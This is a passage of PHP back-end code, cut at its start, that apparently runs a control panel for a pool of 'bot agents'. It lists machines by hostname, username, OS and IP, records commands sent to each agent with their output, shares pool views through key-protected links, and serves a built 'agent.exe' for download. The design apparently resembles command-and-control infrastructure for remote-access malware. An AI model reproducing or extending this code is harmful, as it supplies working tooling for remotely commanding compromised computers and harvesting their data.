        }
        return [];
    }
    return bot_agent_share_payload([
        'share_id' => $shareId,
        'pool_token' => $token,
        'access_key' => $key,
        'build_tag' => $tag,
    ]);
}

function bot_agent_share_collect_agents(PDO $pdo, string $poolToken, string $tag): array {
    $poolToken = bot_agent_pool_token_sanitize($poolToken);
    $tag = bot_agent_tag_or_default($tag);
    if ($poolToken === '') {
        return [];
    }
    try {
        $st = $pdo->prepare("
            SELECT id, hostname, username, os, ip, last_seen, created_at, autostart,
                   COALESCE(build_tag, '') AS build_tag,
                   COALESCE(note, '') AS note,
                   COALESCE(flag, '') AS flag,
                   COALESCE(dex_at, '') AS dex_at
            FROM bot_agents
            WHERE pool_token = ? AND COALESCE(build_tag, '') = ?
            ORDER BY created_at ASC, id ASC
        ");
        $st->execute([$poolToken, $tag]);
    } catch (Throwable $e) {
        try {
            $st = $pdo->prepare("
                SELECT id, hostname, username, os, ip, last_seen, created_at, autostart,
                       COALESCE(build_tag, '') AS build_tag
                FROM bot_agents
                WHERE pool_token = ? AND COALESCE(build_tag, '') = ?
                ORDER BY created_at ASC, id ASC
            ");
            $st->execute([$poolToken, $tag]);
        } catch (Throwable $e2) {
            return [];
        }
    }
    $out = [];
    foreach ($st->fetchAll(PDO::FETCH_ASSOC) ?: [] as $a) {
        $a = function_exists('bot_agent_seen_apply') ? bot_agent_seen_apply($a) : $a;
        if (!isset($a['online'])) {
            $a['online'] = function_exists('bot_agent_online') && bot_agent_online((string)($a['last_seen'] ?? ''), 420, (string)($a['id'] ?? '')) ? 1 : 0;
        }
        $a['autostart'] = (int)($a['autostart'] ?? 0);
        $a['build_tag'] = bot_agent_sanitize_build_tag((string)($a['build_tag'] ?? ''));
        $out[] = $a;
    }
    return $out;
}

function bot_agent_share_collect_jobs(PDO $pdo, string $poolToken, string $tag, string $agentId): array {
    $poolToken = bot_agent_pool_token_sanitize($poolToken);
    $tag = bot_agent_tag_or_default($tag);
    $agentId = preg_replace('/[^a-zA-Z0-9]/', '', $agentId) ?? '';
    if ($poolToken === '' || $agentId === '') {
        return [];
    }
    try {
        $st = $pdo->prepare("
            SELECT j.id, j.command, j.output, j.status, j.created_at, j.done_at
            FROM bot_jobs j
            JOIN bot_agents a ON a.id = j.agent_id
            WHERE j.agent_id = ? AND a.pool_token = ? AND COALESCE(a.build_tag, '') = ?
            ORDER BY j.id DESC LIMIT 80
        ");
        $st->execute([$agentId, $poolToken, $tag]);
        $jobs = array_reverse($st->fetchAll(PDO::FETCH_ASSOC) ?: []);
        foreach ($jobs as &$j) {
            $out = (string)($j['output'] ?? '');
            if (strlen($out) > 16000) {
                $out = substr($out, 0, 16000) . "\n[truncated]";
            }
            $j['output'] = function_exists('cfmd_utf8') ? cfmd_utf8($out) : $out;
            $j['command'] = function_exists('cfmd_utf8') ? cfmd_utf8((string)($j['command'] ?? '')) : (string)($j['command'] ?? '');
        }
        unset($j);
        return $jobs;
    } catch (Throwable $e) {
        return [];
    }
}

function bot_agent_share_agent_ok(PDO $pdo, string $poolToken, string $tag, string $agentId): bool {
    $poolToken = bot_agent_pool_token_sanitize($poolToken);
    $tag = bot_agent_tag_or_default($tag);
    $agentId = preg_replace('/[^a-zA-Z0-9]/', '', $agentId) ?? '';
    if ($poolToken === '' || $agentId === '') {
        return false;
    }
    try {
        $st = $pdo->prepare("
            SELECT 1 FROM bot_agents
            WHERE id = ? AND pool_token = ? AND COALESCE(build_tag, '') = ?
            LIMIT 1
        ");
        $st->execute([$agentId, $poolToken, $tag]);
        return (bool)$st->fetchColumn();
    } catch (Throwable $e) {
        return false;
    }
}

function bot_agent_share_cookie_name(string $shareId): string {
    $id = preg_replace('/[^a-fA-F0-9]/', '', $shareId) ?? '';
    return 'ba_' . $id;
}

function bot_agent_share_cookie_value(string $shareId, string $keyNorm): string {
    $secret = function_exists('stream_stats_share_secret')
        ? stream_stats_share_secret()
        : hash('sha256', (defined('BASE_KEY') ? BASE_KEY : '') . '|ba-share');
    return hash_hmac('sha256', 'ba|' . strtolower($shareId) . '|' . $keyNorm, $secret);
}

function bot_agent_share_set_cookie(string $shareId, string $keyNorm): void {
    $shareId = preg_replace('/[^a-fA-F0-9]/', '', $shareId) ?? '';
    if ($shareId === '' || $keyNorm === '') {
        return;
    }
    $name = bot_agent_share_cookie_name($shareId);
    $val = bot_agent_share_cookie_value($shareId, $keyNorm);
    $secure = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off');
    setcookie($name, $val, [
        'expires' => time() + 86400 * 30,
        'path' => '/ba/' . $shareId,
        'secure' => $secure,
        'httponly' => true,
        'samesite' => 'Lax',
    ]);
    $_COOKIE[$name] = $val;
}

function bot_agent_share_unlocked(array $share): bool {
    $id = preg_replace('/[^a-fA-F0-9]/', '', (string)($share['share_id'] ?? '')) ?? '';
    $rawKey = (string)($share['access_key'] ?? '');
    $keyNorm = function_exists('stream_stats_key_norm')
        ? stream_stats_key_norm($rawKey)
        : strtoupper(preg_replace('/[^A-Za-z0-9]/', '', $rawKey) ?? '');
    if ($id === '' || $keyNorm === '') {
        return false;
    }
    $posted = function_exists('stream_stats_share_posted_key')
        ? stream_stats_share_posted_key()
        : strtoupper(preg_replace('/[^A-Za-z0-9]/', '', (string)($_POST['key'] ?? $_GET['k'] ?? '')) ?? '');
    if ($posted !== '' && hash_equals($keyNorm, $posted)) {
        return true;
    }
    $cookie = (string)($_COOKIE[bot_agent_share_cookie_name($id)] ?? '');
    $want = bot_agent_share_cookie_value($id, $keyNorm);
    return $cookie !== '' && hash_equals($want, $cookie);
}

function bot_agent_share_payload(?array $share): array {
    $sid = (string)($share['share_id'] ?? '');
    $key = (string)($share['access_key'] ?? '');
    $tag = bot_agent_sanitize_build_tag((string)($share['build_tag'] ?? ''));
    return [
        'ok' => 1,
        'share_id' => $sid,
        'url_path' => bot_agent_share_public_path($sid),
        'access_key' => $key,
        'key_display' => function_exists('stream_stats_key_display') ? stream_stats_key_display($key) : $key,
        'build_tag' => $tag,
        'filename' => bot_agent_download_basename($tag),
    ];
}

function bot_agent_serve_download(PDO $pdo, array $pool, string $tag = ''): void {
    $token = bot_agent_pool_token_sanitize((string)($pool['token'] ?? ''));
    $tag = bot_agent_tag_or_default($tag !== '' ? $tag : (string)($pool['agent_build_tag'] ?? ''));
    $path = bot_agent_build_file($token, $tag);
    if ($token === '' || !is_file($path) || filesize($path) < 4096) {
        $path = bot_agent_exe_path($token);
    }
    if ($token === '' || !is_file($path) || filesize($path) < 4096) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'not found';
        exit;
    }
    bot_agent_send_file($path, bot_agent_download_basename($tag));
}

function bot_agent_serve_public(PDO $pdo, array $pool): void {
    $token = bot_agent_pool_token_sanitize((string)($pool['token'] ?? ''));
    if ($token === '' || !(int)($pool['enabled'] ?? 0)) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'gone';
        exit;
    }
    if (!bot_agent_is_built($token)) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'gone';
        exit;
    }
    launch_once_gate($pdo, $token);
    $path = bot_agent_exe_path($token);
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="agent.exe"');
    header('Content-Length: ' . (string)filesize($path));
    header('Cache-Control: no-store');
    readfile($path);
    exit;
}
